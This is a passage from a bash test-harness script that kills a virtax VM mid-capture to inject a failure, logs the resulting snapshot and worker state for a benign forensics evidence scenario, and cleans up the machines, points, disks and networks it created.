    flog "attempt $attempt: vx machine capture rc=$rc stdout=$(head -c 300 "$fi/midcap-$attempt.json" | tr '\n' ' ') stderr=$(head -c 300 "$fi/midcap-$attempt.err" | tr '\n' ' ')"
    set +e
    "$VX" machine get "$km" --json > "$fi/midcap-$attempt-machine.json" 2>&1
    local km_get_rc=$?
    set -e
    local km_phase
    km_phase=$(jq -r '.phase // "absent"' "$fi/midcap-$attempt-machine.json" 2>/dev/null || echo absent)
    points_after=$("$VX" point list --json 2>/dev/null | jq -r '.points[].id' | tr '\n' ' ')
    new_points=""
    for p in $points_after; do
      case " $points_before " in *" $p "*) ;; *) new_points="$new_points $p" ;; esac
    done
    new_points=$(echo $new_points)
    local held_poisoned=false held_txt
    held_txt=$(cat /var/lib/virtax/worker/held.json 2>/dev/null || sudo -n cat /var/lib/virtax/worker/held.json 2>/dev/null || echo '{}')
    echo "$held_txt" > "$fi/held-after-midcap-$attempt.json"
    if echo "$held_txt" | jq -e '.. | objects | select(.unsure == true)' >/dev/null 2>&1; then held_poisoned=true; fi
    flog "attempt $attempt: machine get rc=$km_get_rc phase=$km_phase new_points=[${new_points}] held_unsure_any=$held_poisoned held.json=$(echo "$held_txt" | head -c 300 | tr '\n' ' ')"
    "$VX" machine list > "$fi/midcap-$attempt-machines.txt" 2>&1 || true
    "$VX" point list > "$fi/midcap-$attempt-points.txt" 2>&1 || true
    flog "attempt $attempt: worker=$(systemctl is-active virtax-worker 2>&1 || true) machines=$(grep -c mch_ "$fi/midcap-$attempt-machines.txt" 2>/dev/null || true)"
    journalctl -u virtax-worker --since "-3 min" --no-pager 2>/dev/null | tail -15 > "$fi/midcap-$attempt-journal.txt" || true
    local cap_outcome="failed"
    if [ "$rc" = "0" ]; then cap_outcome="completed-before-kill"; fi
    printf 'RESULT experiment2 attempt=%s delay_s=%s fault="SIGKILL disposable machine VMM mid-capture" capture_rc=%s capture_outcome=%s machine_phase=%s new_point_created=%s held_json_unsure=%s worker_active=%s\n' "$attempt" "$delay" "$rc" "$cap_outcome" "$km_phase" "$([ -n "$new_points" ] && echo true || echo false)" "$held_poisoned" "$(systemctl is-active virtax-worker 2>&1 || true)" >> "$fi_log"
    # cleanup this attempt's machine and any orphan point
    set +e
    timeout 20 "$VX" machine stop --force --wait "$km" >/dev/null 2>&1
    timeout 20 "$VX" machine remove --disks all "$km" >/dev/null 2>&1
    for p in $new_points; do timeout 20 "$VX" point remove "$p" >/dev/null 2>&1 || true; done
    set -e
    if "$VX" machine get "$km" >/dev/null 2>&1; then
      flog "attempt $attempt: WARN disposable machine $km could not be removed after kill (left in vx state; recorded honestly)"
      break
    fi
    points_before=$("$VX" point list --json 2>/dev/null | jq -r '.points[].id' | tr '\n' ' ')
    if [ "$rc" != "0" ]; then
      flog "attempt $attempt: mid-capture kill observed (capture rc=$rc); experiment 2 complete"
      break
    fi
    if [ "$attempt" -lt 4 ]; then
      kdisk=$("$VX" disk from-image python:3.12-slim --name "ep-kill-img-$attempt-$RUN" --json | jq -r .id)
      "$VX" disk wait "$kdisk" >/dev/null
      km=$("$VX" machine create "$kdisk" --name "ep-kill-$RUN-$attempt" --cpus 1 --memory 512M --net "eth0=$knet" --egress eth0=none --wait --json -- python3 -c "import time; time.sleep(1000000)" | jq -r .id)
      flog "fresh disposable machine for next attempt: $km"
    fi
    attempt=$((attempt + 1))
  done
  # post-experiment guard check: can the main victim still be captured?
  local post_rc=0
  clean_victim_markers
  run_capture "ep-post-midcap-guard" "$fi/post-guard-capture.json" "$fi/post-guard-capture.err"
  post_rc=$CAP_RC
  if [ "$post_rc" = "0" ]; then
    local pg_point
    pg_point=$(jq -r .point_id "$fi/post-guard-capture.json")
    "$VX" point remove "$pg_point" >/dev/null 2>&1 || true
    flog "post-experiment guard check: twin capture of the victim still succeeds (rc=0, point=$pg_point removed)"
  else
    flog "post-experiment guard check: twin capture of the victim FAILED rc=$post_rc err=$(head -c 300 "$fi/post-guard-capture.err" | tr '\n' ' ')"
  fi
  local post_held_unsure=false
  if cat /var/lib/virtax/worker/held.json 2>/dev/null | jq -e '.. | objects | select(.unsure == true)' >/dev/null 2>&1; then post_held_unsure=true; fi
  printf 'RESULT experiment2_guard victim_capture_after_midcap_kill_rc=%s held_json_unsure_any=%s\n' "$post_rc" "$post_held_unsure" >> "$fi_log"
  # cleanup disposable net
  "$VX" machine list > "$fi/final-machines.txt" 2>&1 || true
  "$VX" point list > "$fi/final-points.txt" 2>&1 || true
  "$VX" disk list > "$fi/final-disks.txt" 2>&1 || true
  "$VX" network remove "$knet" >/dev/null 2>&1 || true

  {
    echo "# results/boxd/failure_injection.log — evidence program failure injection (HOME-129 / HOME-326)"
    echo "# Host: $HOST_DESC; stock virtax 0.1.26; controlled benign scenario (DVWA + benign beacon + mock C2)."
    echo "# Raw artifacts (stage JSONs, journal tails, ps snapshots) are under evidence/evidence-program/$RUN/failure/ (gitignored)."
    echo ""
    cat "$fi_log"
  } > "$REPO/results/boxd/failure_injection.log"
  log "failure injection complete -> results/boxd/failure_injection.log"
}

mode_summarize() {
  python3 "$REPO/scripts/bench_emit.py" summary --out "results/boxd/summary.md"
}

mode_cleanup() {
  load_env
  log "cleanup case $CASE"
  for m in "${VICTIM_MACHINE:-}" "${C2_MACHINE:-}"; do
    [ -n "$m" ] || continue
    "$VX" machine stop --force --wait "$m" >/dev/null 2>&1 || true
    "$VX" machine remove --disks all "$m" >/dev/null 2>&1 || true
  done
  # remove any remaining machines/points/disks/networks created by this case (names prefixed ep- or ep-$RUN)
  for m in $("$VX" machine list --json 2>/dev/null | jq -r '.machines[]? | select(.name|test("^ep-|^cf-fork-|^aa-fork-|^ep-fi-")) | .id' 2>/dev/null || true); do
    "$VX" machine stop --force --wait "$m" >/dev/null 2>&1 || true
    "$VX" machine remove --disks all "$m" >/dev/null 2>&1 || true
  done
  for p in $("$VX" point list --json 2>/dev/null | jq -r '.points[]?.id' 2>/dev/null || true); do
    "$VX" point remove "$p" >/dev/null 2>&1 || true
  done
  for n in $("$VX" network list --json 2>/dev/null | jq -r '.networks[]? | select(.name|test("^ep-")) | .id' 2>/dev/null || true); do
    "$VX" network remove "$n" >/dev/null 2>&1 || true
  done
  for d in $("$VX" disk list --json 2>/dev/null | jq -r '.disks[]? | select(.name|test("^ep-")) | .id' 2>/dev/null || true); do
    "$VX" disk remove "$d" >/dev/null 2>&1 || true
  done
  rm -rf "$CASE" 2>/dev/null || true
  "$VX" machine list 2>&1 | head -5 || true
  "$VX" point list 2>&1 | head -5 || true
  "$VX" disk list 2>&1 | head -5 || true
  "$VX" cluster pool 2>&1 | head -4 || true
}

case "$MODE" in
  setup) mode_setup ;;
  capture-fork) mode_capture_fork ;;
  acquire-analyze) mode_acquire_analyze ;;
  failure) mode_failure ;;
  summarize) mode_summarize ;;
  cleanup) mode_cleanup ;;
  all)
    mode_setup
    load_env
    mode_capture_fork
    mode_acquire_analyze
    mode_failure
    mode_summarize
    ;;
  *) die "unknown MODE=$MODE (setup|capture-fork|acquire-analyze|failure|summarize|cleanup|all)" ;;
esac
